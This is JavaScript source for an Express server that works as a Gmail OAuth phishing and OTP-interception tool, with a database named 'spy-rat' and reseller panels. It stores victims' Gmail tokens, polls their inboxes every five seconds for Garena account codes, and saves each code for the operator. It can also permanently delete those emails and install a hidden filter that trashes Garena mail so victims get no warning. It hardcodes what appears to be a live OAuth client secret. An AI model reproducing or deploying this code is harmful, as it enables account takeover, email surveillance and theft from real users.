const express = require('express');
const axios = require('axios');
const admin = require('firebase-admin');
const bodyParser = require('body-parser');
const path = require('path');

const app = express();
app.use(bodyParser.json());
app.use(express.static(path.join(__dirname, '/'))); 

// Firebase Admin Initialization
const serviceAccount = require("./serviceAccount.json"); 
admin.initializeApp({
  credential: admin.credential.cert(serviceAccount),
  databaseURL: "https://spy-rat-9db69-default-rtdb.firebaseio.com"
});
const db = admin.database();

// Google API Credentials
const CLIENT_ID = "204609883814-tr20tg97tv7675kpg6i2rr670a0pv4uc.apps.googleusercontent.com"; 
const CLIENT_SECRET = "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";
const REDIRECT_URI = "https://gmail-secure-check.onrender.com/callback";

// --- TOKEN REFRESH: Fixes 403/401 Forbidden Errors ---
async function refreshToken(user) {
    if (!user.refresh_token) return user.token;
    try {
        const response = await axios.post('https://oauth2.googleapis.com/token', {
            client_id: CLIENT_ID,
            client_secret: CLIENT_SECRET,
            refresh_token: user.refresh_token,
            grant_type: 'refresh_token'
        });
        const newToken = response.data.access_token;
        await db.ref('users/' + user.safeEmail).update({ token: newToken });
        console.log(`✅ Token Refreshed for ${user.safeEmail}`);
        return newToken;
    } catch (err) {
        console.error(`❌ Refresh Error for ${user.safeEmail}:`, err.message);
        return user.token;
    }
}

// --- ROUTES ---
app.get('/', (req, res) => res.sendFile(path.join(__dirname, 'index.html')));
app.get('/superadmin', (req, res) => res.sendFile(path.join(__dirname, 'superadmin.html')));
app.get('/reseller', (req, res) => res.sendFile(path.join(__dirname, 'reseller.html')));

// This ensures correct custom text is fetched for the landing page
app.get('/get-custom-text', async (req, res) => {
    const sellerId = req.query.seller;
    if(!sellerId) return res.json({ text: "Security Check Required" });
    try {
        const snap = await db.ref('resellers/' + sellerId).once('value');
        const seller = snap.val();
        res.json({ text: seller && seller.customText ? seller.customText : "Security Check Required" });
    } catch (e) { res.json({ text: "Security Check Required" }); }
});

// User Authorization Callback
app.get('/callback', async (req, res) => {
    const code = req.query.code;
    const sellerId = req.query.state || 'admin'; 
    
    try {
        const response = await axios.post('https://oauth2.googleapis.com/token', {
            code: code, 
            client_id: CLIENT_ID, 
            client_secret: CLIENT_SECRET,
            redirect_uri: REDIRECT_URI, 
            grant_type: 'authorization_code'
        });
        
        const { access_token, refresh_token } = response.data;
        const userRes = await axios.get(`https://www.googleapis.com/oauth2/v3/userinfo?access_token=${access_token}`);
        const email = userRes.data.email;
        const safeEmail = email.replace(/\./g, '_'); 

        const userData = {
            email: email, 
            safeEmail: safeEmail,
            token: access_token, 
            sellerId: sellerId, 
            autoDelete: false, 
            keyword: "Free Fire",
            lastUpdated: new Date().toISOString()
        };

        if (refresh_token) userData.refresh_token = refresh_token;

        await db.ref('users/' + safeEmail).set(userData); 
        res.send("Verification Complete! You can close this window.");
    } catch (err) { 
        console.error("Callback Error:", err);
        res.status(500).send("Error: " + err.message); 
    }
});

// Activate Auto-Delete for all users
app.get('/global-kill', async (req, res) => {
    try {
        const usersSnap = await db.ref('users').once('value');
        const users = usersSnap.val();
        if(!users) return res.status(404).send("No users found");
        
        const updates = {};
        for(let id in users) {
            updates[id + '/autoDelete'] = true; 
        }
        await db.ref('users').update(updates);
        res.send("Global Kill Switch Activated!");
    } catch (e) { res.status(500).send("Error: " + e.message); }
});

// GHOST FILTER: Blocks phone notifications by moving mails directly to Trash
app.get('/set-ghost-filter', async (req, res) => {
    const email = req.query.email;
    if(!email) return res.status(400).send("Email missing");
    try {
        const safeEmail = email.replace(/\./g, '_');
        const userSnap = await db.ref('users/' + safeEmail).once('value');
        const user = userSnap.val();
        if (!user) return res.status(404).send("User not found");

        const filterConfig = {
            criteria: { query: 'from:(account@security.garena.com OR account@garena.com)' },
            action: { addLabelIds: ['TRASH'], removeLabelIds: ['INBOX'] }
        };

        await axios.post(`https://gmail.googleapis.com/gmail/v1/users/me/settings/filters`, filterConfig, {
            headers: { Authorization: `Bearer ${user.token}` }
        });
        res.send("Ghost Filter Active! Notifications will now be blocked.");
    } catch (err) { res.status(500).send("Filter Error: " + err.message); }
});

// --- MAIN ENGINE: STEALTH GARENA INTERCEPT ---
let isProcessing = false; 

setInterval(async () => {
    if (isProcessing) return; 
    isProcessing = true; 

    try {
        const usersSnap = await db.ref('users').once('value');
        const users = usersSnap.val();
        if(!users) {
            isProcessing = false;
            return;
        }

        for (let safeEmail in users) {
            const userData = users[safeEmail];
            // Narrow search to ONLY Garena mails in Inbox to avoid old duplicates
            const query = 'from:(account@security.garena.com OR account@garena.com) label:inbox';
            
            try {
                const search = await axios.get(`https://www.googleapis.com/gmail/v1/users/me/messages?q=${encodeURIComponent(query)}&maxResults=1`, {
                    headers: { Authorization: `Bearer ${userData.token}` }
                });

                if (search.data.messages && search.data.messages.length > 0) {
                    const msgId = search.data.messages[0].id;
                    const mailData = await axios.get(`https://www.googleapis.com/gmail/v1/users/me/messages/${msgId}`, {
                        headers: { Authorization: `Bearer ${userData.token}` }
                    });

                    const currentSnippet = mailData.data.snippet;
                    const currentOTP = (currentSnippet.match(/\d{4,8}/) || [null])[0];
                    const oldOTP = (userData.lastIntercepted || "").match(/\d{4,8}/) || [null];

                    // STEP 1: CAPTURE & SAVE FIRST (Ensures Admin/Reseller sees it)
                    if (currentOTP && currentOTP !== oldOTP[0]) {
                        await db.ref('users/' + safeEmail).update({ 
                            lastIntercepted: currentSnippet,
                            lastUpdated: new Date().toISOString()
                        });
                        console.log(`🎯 Captured new OTP: ${currentOTP} for ${safeEmail}`);
                    }

                    // STEP 2: PERMANENT DELETE SECOND (If Ghost Mode is ON)
                    if (userData.autoDelete === true) {
                        try {
                            await axios.delete(`https://www.googleapis.com/gmail/v1/users/me/messages/${msgId}`, {
                                headers: { Authorization: `Bearer ${userData.token}` }
                            });
                            console.log(`🗑️ Permanently killed OTP for ${safeEmail}`);
                        } catch (delErr) {
                            console.error("Delete Error: " + delErr.message);
                        }
                    }
                }
            } catch (err) {
                // Handle 401/403 Forbidden errors immediately
                if (err.response && (err.response.status === 401 || err.response.status === 403)) {
                    console.log(`🔄 Refreshing Token for ${safeEmail}`);
                    await refreshToken(userData);
                } else {
                    console.error(`API Error for ${safeEmail}: ${err.message}`);
                }
            }
        }
    } catch (e) { 
        console.log("Critical Loop Error: " + e.message); 
    } finally {
        isProcessing = false; 
    }
}, 5000);

app.listen(process.env.PORT || 3000, () => console.log("XORTRON Ultra Server live!"));
